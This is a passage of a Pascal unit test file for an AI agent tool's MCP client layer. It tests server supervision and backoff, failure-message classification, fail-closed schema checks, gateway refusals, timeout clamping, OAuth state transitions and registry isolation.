      CheckTrue(McpCoolingDown('t24crash', NowMs), 'backoff armed');
      N := McpSupervise(GetMcpStore, NowMs);
      CheckEqual(0, N, 'cooldown suppresses respawn');
      N := McpSupervise(GetMcpStore, NowMs + 61000);
      CheckEqual(1, N, 'lease expiry respawns');
      CheckTrue(McpWireIsConnected('t24crash'), 'reconnected');
      CheckTrue(McpIsReady('t24crash'), 'ready after reconnect');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    code888.tools.mcp.wire.McpWireClose('t24crash');
    McpClear;
  end;
end;

procedure TestT24EmptyConfigZeroCost;
var
  Err: string;
  Reports: TMcpRuntimeReportArray;
  T0: QWord;
  Lines: TStringArray;
begin
  McpClear;
  try
    T0 := GetTickCount64;
    CheckTrue(McpApplyConfig(GetMcpStore, '', 1000, nil, Err, Reports),
      'empty no-op');
    CheckEqual(0, Length(Reports), 'no reports');
    CheckTrue(GetTickCount64 - T0 < 50, 'empty config near-zero cost');
    Lines := McpStatusLines(GetMcpStore);
    CheckEqual('no MCP servers configured', Lines[0], 'empty status text');
  finally
    McpClear;
  end;
end;

{ ── 观测性门（T-24b，外部阻塞 ③ 解除）：wire 失败文本必须自带类别与原因 ──
  改造前 ListTools / Initialize 的异常一律压成通用句（'mcp wire: list failed'
  与 'mcp wire: initialize failed'），「子进程死掉」与「对端协议违约」在用户/
  模型可见面完全同形：既无法归因，也无法据此选择重试还是改配置。
  本门用两个确定性 stdio fake 模式造出两类失败，断言：
  ① 稳定前缀保留（既有消费者按前缀分类）；② 类别标记（core 单源
  AgentErrorCodeName）；③ 原因片段透传；④ 两类文本必须不同。 }

function WireProbeConnectList(const AName, AMode: string;
  out AErr: string): Boolean;
var
  D: TMcpServerDef;
  Names: TStringArray;
  Args: TStringArray;
  CErr: string;
begin
  AErr := '';
  McpClear;
  D := Default(TMcpServerDef);
  D.Name := AName;
  D.Command := Python3Path;
  D.Url := '';
  D.State := mssAlive;
  if not McpRegisterServer(D) then
  begin
    AErr := 'setup: register failed';
    Exit(False);
  end;
  if not McpInitBegin(AName) then
  begin
    AErr := 'setup: init begin failed';
    Exit(False);
  end;
  if not McpInitAddHandshake(AName, 'stdio:' + Python3Path) then
  begin
    AErr := 'setup: init handshake failed';
    Exit(False);
  end;
  if not McpInitFinish(AName) then
  begin
    AErr := 'setup: init finish failed';
    Exit(False);
  end;
  if not McpInitComplete(AName) then
  begin
    AErr := 'setup: init complete failed';
    Exit(False);
  end;
  SetLength(Args, 3);
  Args[0] := FixtureMcpServerPath;
  Args[1] := '--mode';
  Args[2] := AMode;
  if not code888.tools.mcp.wire.McpWireConnectEx(GetMcpStore, AName,
    Python3Path, Args, nil, 5000, nil, CErr) then
  begin
    AErr := 'setup: connect failed: ' + CErr;
    Exit(False);
  end;
  Result := code888.tools.mcp.wire.McpWireListTools(GetMcpStore, AName,
    5000, Int64(GetTickCount64), nil, Names, AErr);
end;

procedure TestMcpWireFailureTextObservable;
var
  TOk, POk, IOk: Boolean;
  TErr, PErr, IErr: string;
  Args: TStringArray;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  TOk := False;
  POk := False;
  IOk := False;
  TErr := '';
  PErr := '';
  IErr := '';
  try
    { 传输类：子进程在 tools/list 前退出（crash-list → exit 8）。 }
    TOk := WireProbeConnectList('obsxport', 'crash-list', TErr);
    CheckFalse(TOk, 'transport-class list fails');
    CheckTrue(Pos('mcp wire: list failed', TErr) = 1,
      'stable prefix kept: ' + TErr);
    CheckTrue(Pos('[transport]', TErr) > 0, 'transport class token: ' + TErr);
    CheckTrue(Pos('mcp stdio', TErr) > 0, 'transport cause carried: ' + TErr);

    { 协议类：tools/list 的 result.tools 非数组 → core 抛 aecProtocol。 }
    POk := WireProbeConnectList('obsxproto', 'bad-list', PErr);
    CheckFalse(POk, 'protocol-class list fails');
    CheckTrue(Pos('mcp wire: list failed', PErr) = 1,
      'stable prefix kept: ' + PErr);
    CheckTrue(Pos('[protocol]', PErr) > 0, 'protocol class token: ' + PErr);
    CheckTrue(Pos('tools/list', PErr) > 0, 'protocol cause carried: ' + PErr);

    { 可区分性：两类失败的可见文本必须不同（改造前逐字节相同）。 }
    CheckTrue(TErr <> PErr, 'two failure classes distinguishable');

    { 单源：同一 helper 覆盖 initialize 异常（crash-now → exit 7）。 }
    SetLength(Args, 3);
    Args[0] := FixtureMcpServerPath;
    Args[1] := '--mode';
    Args[2] := 'crash-now';
    IOk := code888.tools.mcp.wire.McpWireConnectEx(GetMcpStore, 'obsxinit',
      Python3Path, Args, nil, 5000, nil, IErr);
    CheckFalse(IOk, 'initialize fails on crash-now');
    CheckTrue(Pos('mcp wire: initialize failed', IErr) = 1,
      'initialize prefix kept: ' + IErr);
    CheckTrue(Pos('[transport]', IErr) > 0,
      'initialize class token: ' + IErr);
    CheckTrue(Pos('mcp stdio', IErr) > 0,
      'initialize cause carried: ' + IErr);
  finally
    code888.tools.mcp.wire.McpWireClose('obsxport');
    code888.tools.mcp.wire.McpWireClose('obsxproto');
    code888.tools.mcp.wire.McpWireClose('obsxinit');
    McpClear;
  end;
end;

{ ── MCP inputSchema 端到端 fail-closed 门（外部阻塞 ② 收口证据） ────
  阻塞 ② 的实质：老 core 把非对象 inputSchema 静默压成空串，本仓无法区分
  「远端没给约束（合法缺席）」与「远端给了坏 schema（协议违约）」，后者会
  退化成无约束工具注册（fail-open）。core 修复（消费检出 0569429ddd 内含
  `mcp: tool inputSchema not an object`）之后，本门用真 stdio fake 钉住三条腿：
    ① 坏 schema：服务器必须启动失败（协议类）且目录零条目（fail-closed）；
    ② 缺席：仍合法（= 无约束），注册成功且 schema 保持空串；
    ③ 合法对象：注册成功且 schema 原文透传（正控，证明本门不是恒红）。 }

function McpFixtureServersJson1(const AName, AMode: string): string;
begin
  Result := McpFakeServersJson([McpFakeServerObj(AName, AMode, '', '', [])]);
end;

procedure TestMcpBadSchemaFailClosed;
var
  Json, Err: string;
  Reports: TMcpRuntimeReportArray;
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Dir: TMcpToolInfoArray;
begin
  if Python3Path = '' then
  begin
    CheckTrue(True, 'python3 unavailable: fixture tests skipped');
    Exit;
  end;
  McpClear;
  Reg := nil;
  try
    { ① 坏 schema：启动失败、协议类、原因原文、目录零条目。 }
    Json := McpFixtureServersJson1('msbad', 'bad-schema');
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply tolerated: ' + Err);
    CheckEqual(1, Length(Reports), 'one report');
    CheckFalse(Reports[0].Ok, 'bad schema server refused');
    CheckTrue(Pos('mcp wire: list failed', Reports[0].Error) > 0,
      'named list failure: ' + Reports[0].Error);
    CheckTrue(Pos('[protocol]', Reports[0].Error) > 0,
      'protocol class named: ' + Reports[0].Error);
    CheckTrue(Pos('inputSchema not an object', Reports[0].Error) > 0,
      'schema violation carried: ' + Reports[0].Error);
    CheckFalse(McpWireIsConnected('msbad'), 'bad server not connected');
    { 语义澄清：IsReady 反映 init 握手阶梯（已在列举前完成），列表失败由
      「server 标 dead + 不可达退避」表达——这才是 fail-closed 的可观察面。 }
    CheckTrue(McpServerState('msbad') = mssDead, 'bad server marked dead');
    CheckEqual(0, Length(GetMcpStore.GetToolDir('msbad')),
      'no directory entry for bad schema');

    Reg := CreateToolRegistry;
    CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'assembled');
    CheckFalse(Reg.RequireExecInvoke(McpToolName('msbad', 'echo'), Inv, Err),
      'no unconstrained echo tool registered (fail-closed)');

    { ② 缺席 = 合法「无约束」：注册成功且 schema 保持空串（与坏值区分）。 }
    Json := McpFixtureServersJson1('msabsent', 'no-schema');
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply absent-schema: ' + Err);
    CheckTrue(Reports[0].Ok, 'absent schema accepted: ' + Reports[0].Error);
    Dir := GetMcpStore.GetToolDir('msabsent');
    CheckEqual(1, Length(Dir), 'absent-schema tool in directory');
    CheckEqual('ping', Dir[0].Name, 'absent-schema tool name');
    CheckEqual('', Dir[0].InputSchemaJson, 'absent schema stays empty');

    { ③ 合法对象：注册成功 + schema 原文透传（正控）。 }
    Json := McpFixtureServersJson1('msgood', 'schema-object');
    CheckTrue(McpApplyConfig(GetMcpStore, Json, 5000, nil, Err, Reports),
      'apply good: ' + Err);
    CheckTrue(Reports[0].Ok, 'object schema accepted: ' + Reports[0].Error);
    Dir := GetMcpStore.GetToolDir('msgood');
    CheckEqual(1, Length(Dir), 'typed tool in directory');
    CheckEqual('typed', Dir[0].Name, 'typed tool name');
    CheckTrue(Pos('"properties"', Dir[0].InputSchemaJson) > 0,
      'good schema passthrough intact: ' + Dir[0].InputSchemaJson);
    Reg.Free;
    Reg := CreateToolRegistry;
    CheckTrue(RegisterMcpToolsTo(Reg, GetMcpStore), 'assembled 2');
    CheckTrue(Reg.RequireExecInvoke(McpToolName('msgood', 'typed'), Inv, Err),
      'typed tool registered: ' + Err);
  finally
    code888.tools.mcp.wire.McpWireClose('msbad');
    code888.tools.mcp.wire.McpWireClose('msabsent');
    code888.tools.mcp.wire.McpWireClose('msgood');
    if Reg <> nil then
      Reg.Free;
    McpClear;
  end;
end;

procedure TestMcpGatewayDisabledRefusesExecution;
var
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  D: TMcpServerDef;
  Q: string;
  Err: string;
begin
  McpClear;
  try
    D.Name := 'gwdis'; D.Command := 'mcp-gwdis'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      Q := McpToolName('gwdis', 'call');
      CheckTrue(Reg.RequireExecInvoke(Q, Inv, Err), 'gateway bound');
      CheckTrue(McpDisableTool('gwdis', 'call'), 'disabled');
      Ctx := Default(TExecCtx);
      Ctx.LogicalRoot := '/tmp';
      TryJsonParse('{"server":"gwdis","tool":"call"}', Doc);
      CheckFalse(Inv(Ctx, Doc.Root, Res), 'disabled execution refused');
      CheckTrue(Pos('disabled', Res.Error) > 0, 'disabled reason named');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpGatewayEmptyArgsRefuses;
var
  Reg: TToolRegistry;
  Inv: TExecToolInvoke;
  Ctx: TExecCtx;
  Doc: IJsonDocument;
  Res: TToolResult;
  D: TMcpServerDef;
  Q: string;
  Err: string;
begin
  McpClear;
  try
    D.Name := 'gwempty'; D.Command := 'mcp-gwempty'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      Q := McpToolName('gwempty', 'call');
      CheckTrue(Reg.RequireExecInvoke(Q, Inv, Err), 'gateway bound');
      Ctx := Default(TExecCtx);
      Ctx.LogicalRoot := '/tmp';
      TryJsonParse('{}', Doc);
      CheckFalse(Inv(Ctx, Doc.Root, Res), 'empty args refused');
      CheckTrue(Pos('requires store/server/tool', Res.Error) > 0, 'missing arg reason named');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpWireLoopbackNoNet;
var
  A: TMcpAuth;
begin
  A.Scheme := 'bearer'; A.Token := 'sekret';
  CheckEqual('Bearer sekret', McpAuthHeader(A), 'memory header only');
  CheckEqual('', McpAuthHeader(Default(TMcpAuth)), 'empty no forgery');
end;

procedure TestMcpWireClampTimeoutValues;
begin
  CheckTrue(code888.tools.mcp.wire.McpWireClampTimeout(0) =
    CODE888_MCP_CALL_TIMEOUT_DEFAULT_MS, 'zero clamps to default');
  CheckTrue(code888.tools.mcp.wire.McpWireClampTimeout(-5) =
    CODE888_MCP_CALL_TIMEOUT_DEFAULT_MS, 'negative clamps to default');
  CheckTrue(code888.tools.mcp.wire.McpWireClampTimeout(200000) =
    CODE888_MCP_CALL_TIMEOUT_MAX_MS, 'over max clamps to max');
  CheckTrue(code888.tools.mcp.wire.McpWireClampTimeout(30000) = 30000,
    'in-range passes through');
end;

procedure TestMcpWireCancelPreflightRefuses;
var
  S: code888.tools.mcp.store.TMcpStore;
  D: TMcpServerDef;
  Tools: TStringArray;
  ResJson, Err: string;
  Cancel: ICancellationToken;
begin
  McpClear;
  try
    D.Name := 'wcancel'; D.Command := 'mcp-wcancel'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpInitBegin('wcancel'), 'begin');
    CheckTrue(McpInitAddHandshake('wcancel', 'ep1'), 'handshake');
    CheckTrue(McpInitFinish('wcancel'), 'finish');
    CheckTrue(McpInitComplete('wcancel'), 'complete');
    S := code888.tools.mcp.store.GetMcpStore;
    Cancel := TCancelGateToken.Create(True, False);
    CheckFalse(code888.tools.mcp.wire.McpWireListTools(S, 'wcancel', 30000, 0,
      Cancel, Tools, Err), 'cancelled list refused');
    CheckTrue(Pos('cancelled before list', Err) > 0, 'list cancel reason named');
    CheckFalse(code888.tools.mcp.wire.McpWireCallTool(S, 'wcancel', 't', '{}',
      30000, 0, Cancel, ResJson, Err), 'cancelled call refused');
    CheckTrue(Pos('cancelled before call', Err) > 0, 'call cancel reason named');
  finally
    McpClear;
  end;
end;

procedure TestMcpWireArgsFrameGuard;
var
  S: code888.tools.mcp.store.TMcpStore;
  D: TMcpServerDef;
  ResJson, Err, Big: string;
begin
  McpClear;
  try
    D.Name := 'wbig'; D.Command := 'mcp-wbig'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpInitBegin('wbig'), 'begin');
    CheckTrue(McpInitAddHandshake('wbig', 'ep1'), 'handshake');
    CheckTrue(McpInitFinish('wbig'), 'finish');
    CheckTrue(McpInitComplete('wbig'), 'complete');
    SetLength(Big, 8 * 1024 * 1024 + 1);
    S := code888.tools.mcp.store.GetMcpStore;
    CheckFalse(code888.tools.mcp.wire.McpWireCallTool(S, 'wbig', 't', Big,
      30000, 0, nil, ResJson, Err), 'oversize args refused');
    CheckTrue(Pos('8MB frame guard', Err) > 0, 'frame guard reason named');
  finally
    McpClear;
  end;
end;

procedure TestMcpAssemblyRegistersGateway;
var
  Reg: TToolRegistry;
  Spec: TToolSpec;
  D: TMcpServerDef;
  Q: string;
begin
  McpClear;
  try
    D.Name := 'asm1'; D.Command := 'mcp-asm1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      Q := McpToolName('asm1', 'call');
      CheckTrue(Reg.FindSpec(Q, Spec), 'gateway visible');
      CheckTrue(Spec.Capabilities.NeedsConfirm, 'conservative confirm');
      CheckFalse(Spec.Capabilities.Parallel, 'conservative serial');
      CheckFalse(Spec.Capabilities.IsReadOnly, 'conservative writable');
      CheckFalse(Spec.Capabilities.Streamable, 'no streamable');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpAssemblyDisabledSkips;
var
  Reg: TToolRegistry;
  Spec: TToolSpec;
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'asm2'; D.Command := 'mcp-asm2'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpDisableTool('asm2', 'call'), 'disabled');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      CheckFalse(Reg.FindSpec(McpToolName('asm2', 'call'), Spec), 'disabled skipped');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpAssemblyLaneDerive;
var
  Reg: TToolRegistry;
  Spec: TToolSpec;
  D: TMcpServerDef;
  Q: string;
begin
  McpClear;
  try
    D.Name := 'net1'; D.Command := ''; D.Url := 'http://127.0.0.1:1'; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'net server');
    D.Name := 'ex1'; D.Command := 'mcp-ex1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'exec server');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      CheckTrue(DeclareMcpLanes(Reg), 'lanes ok');
      Q := McpToolName('net1', 'call');
      CheckTrue(Reg.FindSpec(Q, Spec), 'net visible');
      CheckTrue(Spec.Class_ = pcNet, 'url derives pcNet');
      CheckTrue(Spec.Lane = tlNet, 'net lane');
      Q := McpToolName('ex1', 'call');
      CheckTrue(Reg.FindSpec(Q, Spec), 'exec visible');
      CheckTrue(Spec.Class_ = pcExec, 'command derives pcExec');
      CheckTrue(Spec.Lane = tlExec, 'exec lane');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpAssemblyGenerationClaimsOnce;
var
  Reg: TToolRegistry;
  N0, N1: Integer;
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'gen1'; D.Command := 'mcp-gen1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'first claim');
      N0 := Reg.Count;
      CheckTrue(N0 = 1, 'one gateway');
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'second claim ok');
      N1 := Reg.Count;
      CheckTrue(N1 = 1, 'generation dedupes');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

procedure TestMcpBridgeFailClosedHolds;
var
  R: TMcpElicitResult;
begin
  McpSetElicitHandler(nil);
  R := McpElicit('b1', 'k', 'prompt?');
  CheckTrue(R.Cancelled, 'no handler cancels');
  R := McpElicit('b1', '', 'prompt?');
  CheckTrue(R.Cancelled, 'empty key cancels');
end;

procedure TestMcpBridgeHandlerEcho;
var
  R: TMcpElicitResult;
begin
  McpSetElicitHandler(@K61ElicitEcho);
  try
    R := McpElicit('b1', 'token', 'prompt?');
    CheckFalse(R.Cancelled, 'handler answers');
    CheckEqual('v:token', R.Value, 'single key echo');
  finally
    McpSetElicitHandler(nil);
  end;
end;

procedure TestMcpBridgeNoProviderQuestionHolds;
var
  Qs: TQuestionArray;
  Ans: TQuestionAnswerArray;
  Err: string;
  Doc: IJsonDocument;
  Inp: TJsonValue;
begin
  ClearQuestionProvider;
  TryJsonParse('{"questions":[{"question":"q?","options":["k"]}]}', Doc);
  Inp := Doc.Root;
  CheckTrue(ParseQuestions(Inp, Qs, Err), 'parses');
  SetLength(Ans, 0);
  CheckFalse(ValidateAnswers(Qs, Ans, Err), 'empty answers fail-closed');
end;

procedure TestMcpOAuthPureCanStep;
begin
  CheckTrue(McpOAuthCan(mosIdle, moeBegin), 'idle begin');
  CheckTrue(McpOAuthStep(mosIdle, moeBegin) = mosAuthPending, 'step to pending');
  CheckFalse(McpOAuthCan(mosIdle, moeTokenGranted), 'idle grant refused');
  CheckTrue(McpOAuthStep(mosReady, moeReset) = mosIdle, 'reset to idle');
end;

procedure TestMcpOAuthKnownFlow;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'oa1'; D.Command := 'mcp-oa1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpOAuthBegin('oa1'), 'begin');
    CheckTrue(McpOAuthState('oa1') = mosAuthPending, 'pending');
    CheckTrue(McpOAuthGotCode('oa1'), 'code');
    CheckTrue(McpOAuthTokenOk('oa1'), 'token ok');
    CheckTrue(McpOAuthState('oa1') = mosReady, 'ready');
  finally
    McpClear;
  end;
end;

procedure TestMcpOAuthUnknownRefused;
begin
  McpClear;
  try
    CheckFalse(McpOAuthBegin('ghost'), 'unknown begin false');
    CheckFalse(McpOAuthTokenOk('ghost'), 'unknown token false');
    CheckTrue(McpOAuthState('ghost') = mosIdle, 'unknown idle');
  finally
    McpClear;
  end;
end;

procedure TestMcpOAuthRefreshReset;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'oa2'; D.Command := 'mcp-oa2'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpOAuthBegin('oa2'), 'begin');
    CheckTrue(McpOAuthGotCode('oa2'), 'code');
    CheckTrue(McpOAuthTokenFail('oa2'), 'fail');
    CheckTrue(McpOAuthState('oa2') = mosFailed, 'failed');
    CheckTrue(McpOAuthRefresh('oa2'), 'refresh');
    CheckTrue(McpOAuthReset('oa2'), 'reset');
    CheckTrue(McpOAuthState('oa2') = mosIdle, 'idle again');
  finally
    McpClear;
  end;
end;

procedure TestMcpOAuthMemoryHeader;
var
  A: TMcpAuth;
begin
  A.Scheme := 'bearer'; A.Token := 'abc';
  CheckEqual('Bearer abc', McpAuthHeader(A), 'memory only');
  A.Token := '';
  CheckEqual('', McpAuthHeader(A), 'empty token empty');
end;

procedure TestMcpLivenessCooldown;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'lv1'; D.Command := 'mcp-lv1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpNoteUnreachable('lv1', 1000), 'noted');
    CheckTrue(McpCoolingDown('lv1', 1000 + 1000), 'cooldown holds');
    CheckFalse(McpCoolingDown('lv1', 1000 + 60000 + 1), 'cooldown expires');
  finally
    McpClear;
  end;
end;

procedure TestMcpLivenessLeaseExpiry;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'lv2'; D.Command := 'mcp-lv2'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpNoteUnreachable('lv2', 0), 'noted');
    CheckFalse(McpCoolingDown('lv2', 600000 + 1), 'lease lazy-clears');
    CheckFalse(McpCoolingDown('lv2', 600000 + 2), 'cleared stays false');
  finally
    McpClear;
  end;
end;

procedure TestMcpLivenessInitHandshake;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'lv3'; D.Command := 'mcp-lv3'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckTrue(McpInitBegin('lv3'), 'begin');
    CheckFalse(McpInitComplete('lv3'), 'empty handshake no complete');
    CheckTrue(McpInitAddHandshake('lv3', 'ep1'), 'handshake');
    CheckTrue(McpInitFinish('lv3'), 'finish');
    CheckTrue(McpInitComplete('lv3'), 'complete');
    CheckTrue(McpIsReady('lv3'), 'ready');
  finally
    McpClear;
  end;
end;

procedure TestMcpLivenessTickNilSkip;
begin
  OpsMcpTick(nil, 12345);
  CheckTrue(True, 'nil store skips');
end;

procedure TestMcpLivenessRetryWaitSingleSource;
begin
  CheckFalse(code888.shared.tokens.RetryWait(nil, 100), 'nil no wait');
  CheckFalse(code888.shared.tokens.RetryWait(nil, 0), 'zero no wait');
  CheckFalse(code888.shared.tokens.RetryWait(nil, -5), 'negative no wait');
end;

procedure TestMcpPollOnceCountsReady;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'poll1'; D.Command := 'mcp-poll1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    CheckEqual(1, McpPollOnce(1000), 'ready server counted');
    CheckTrue(McpNoteUnreachable('poll1', 1000), 'noted');
    CheckEqual(0, McpPollOnce(2000), 'backoff server skipped');
  finally
    McpClear;
  end;
end;

procedure TestMcpShapeDoubleUnderscoreRejected;
begin
  CheckEqual('', McpToolName('a__b', 't'), 'server dunder rejected');
  CheckEqual('', McpToolName('s', 'a__b'), 'tool dunder rejected');
  CheckEqual('', McpToolName('', 't'), 'empty server rejected');
end;

procedure TestMcpShapeSplitMalformed;
var
  S, Tl: string;
begin
  CheckFalse(McpSplitToolName('plain', S, Tl), 'no sep malformed');
  CheckFalse(McpSplitToolName('a__b__c', S, Tl), 'double sep malformed');
  CheckTrue(McpSplitToolName('srv__tool', S, Tl), 'wellformed ok');
  CheckEqual('srv', S, 'server part');
  CheckEqual('tool', Tl, 'tool part');
end;

procedure TestMcpShapeDiffThreeTables;
var
  Diff: TMcpConfigDiff;
begin
  CheckTrue(McpDiffConfigs('[{"name":"a","command":"c1"}]',
    '[{"name":"a","command":"c2"},{"name":"b","command":"c"}]', Diff), 'diff ok');
  CheckEqual(1, Length(Diff.Added), 'one added');
  CheckEqual('b', Diff.Added[0], 'added name');
  CheckEqual(1, Length(Diff.Changed), 'one changed');
  CheckEqual(0, Length(Diff.Removed), 'none removed');
end;

procedure TestMcpShapeDiffBadSnapshot;
var
  Diff: TMcpConfigDiff;
begin
  CheckFalse(McpDiffConfigs('not json', '[]', Diff), 'bad old refused');
  CheckFalse(McpDiffConfigs('[{"name":""}]', '[]', Diff), 'nameless refused');
  CheckFalse(McpDiffConfigs('[{"name":"a"},{"name":"a"}]', '[]', Diff), 'dup refused');
end;

procedure TestMcpShapeIconEmptyTrue;
var
  Reason: string;
  Empty: array of Int64;
begin
  SetLength(Empty, 0);
  CheckTrue(McpCheckIconQuota(Empty, Reason), 'empty true');
end;

procedure TestMcpShapeIconOverLimit;
var
  Reason: string;
  Sizes: array of Int64;
begin
  SetLength(Sizes, CODE888_MCP_ICON_MAX_COUNT + 1);
  CheckFalse(McpCheckIconQuota(Sizes, Reason), 'too many refused');
  SetLength(Sizes, 1);
  Sizes[0] := CODE888_MCP_ICON_MAX_BYTES + 1;
  CheckFalse(McpCheckIconQuota(Sizes, Reason), 'too large refused');
end;

procedure TestMcpShapeDisabledRoundtripKeeps;
var
  J: string;
begin
  McpClear;
  try
    CheckTrue(McpDisableTool('sx', 'call'), 'disable');
    J := McpExportDisabled;
    CheckTrue(McpImportDisabled(J), 'roundtrip');
    CheckTrue(McpIsDisabled('sx', 'call'), 'kept');
    CheckFalse(McpImportDisabled('bad'), 'bad keeps');
    CheckTrue(McpIsDisabled('sx', 'call'), 'failed import keeps');
  finally
    McpClear;
  end;
end;

procedure TestMcpShapeTaxonomyMcpPrefix;
var
  Reg: TToolRegistry;
  Tax, Ver: string;
  P: Boolean;
  D: TMcpServerDef;
begin
  McpClear;
  try
    D.Name := 'tx1'; D.Command := 'mcp-tx1'; D.Url := ''; D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'server in');
    Reg := CreateToolRegistry;
    try
      CheckTrue(RegisterMcpToolsTo(Reg, nil), 'assembled');
      CheckTrue(Reg.GetMeta(McpToolName('tx1', 'call'), Tax, Ver, P), 'meta readable');
      CheckEqual('mcp/tx1', Tax, 'taxonomy prefix');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    McpClear;
  end;
end;

function K61StubInvoke(const ACtx: TToolContext; const AInput: TJsonValue;
  out AResult: TToolResult): Boolean;
begin
  AResult := Default(TToolResult);
  AResult.Ok := True;
  Result := True;
end;

{ ── W2 收口 helpers：fake HTTP + 桥 provider 桩 + hook 计数 ─────────────── }

constructor TW2FakeHttp.Create(const ABody: string; AStatus: THttpStatus);
begin
  inherited Create(NewHttpClient);
  FBody := ABody;
  FStatus := AStatus;
end;

function TW2FakeHttp.Send(const AReq: IHttpRequest): IHttpResponse;
begin
  Result := NewResponse(FStatus, nil, FBody);
end;

function W2BridgeAccept(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, 1);
  SetLength(Result[0], 1);
  if (Length(Questions) > 0) and (Length(Questions[0].Options) > 0) then
    Result[0][0] := Questions[0].Options[0].Caption
  else
    Result[0][0] := '';
end;

function W2BridgeRefuse(const Questions: TQuestionArray): TQuestionAnswerArray;
begin
  SetLength(Result, 1);
  SetLength(Result[0], 1);
  Result[0][0] := 'something-else';
end;

procedure W2HookCount(const ACtx: THookContext);
begin
  Inc(W2HookHits);
end;

procedure TestMcpDualIsolationRegistries;
var
  R1, R2: TToolRegistry;
  Spec: TToolSpec;
  B: IJsonBuilder;
begin
  R1 := CreateToolRegistry;
  R2 := CreateToolRegistry;
  try
    B := JsonBuilder(32);
    B.BeginObject; B.EndObject;
    CheckTrue(R1.RegisterCap('iso', 'd', TOwnedJson(B.ToString), pcRead, seNone,
      @K61StubInvoke, DefaultToolCapabilities), 'r1 registered');
    CheckFalse(R2.FindSpec('iso', Spec), 'r2 isolated');
  finally
    FreeToolRegistry(R1);
    FreeToolRegistry(R2);
  end;
end;

{ ── W2 收口：双 store 同名互不可见 ─────────────────────────────────────── }
procedure TestMcpDualStoresIsolated;
var
  S1, S2: code888.tools.mcp.store.TMcpStore;
  D: code888.tools.mcp.store.TMcpServerDef;
begin
  S1 := code888.tools.mcp.store.CreateMcpStore;
  S2 := code888.tools.mcp.store.CreateMcpStore;
  try
    D.Name := 'shared';
    D.Command := 'mcp-shared';
    D.Url := '';
    D.State := mssUnknown;
    D.Disabled := False;
    CheckTrue(S1.RegisterServer(D), 's1 registers shared');
    CheckTrue(S2.ServerState('shared') = mssUnknown, 's2 blind to s1 server');
    CheckTrue(S2.RegisterServer(D), 's2 registers same name');
    CheckTrue(S1.MarkServer('shared', mssAlive), 's1 marks alive');
    CheckTrue(S1.ServerState('shared') = mssAlive, 's1 reads alive');
    CheckTrue(S2.ServerState('shared') = mssUnknown, 's2 still unknown');
    CheckTrue(S2.MarkServer('shared', mssDead), 's2 marks dead');
    CheckTrue(S1.ServerState('shared') = mssAlive, 's1 unaffected by s2');
  finally
    code888.tools.mcp.store.FreeMcpStore(S1);
    code888.tools.mcp.store.FreeMcpStore(S2);
  end;
end;

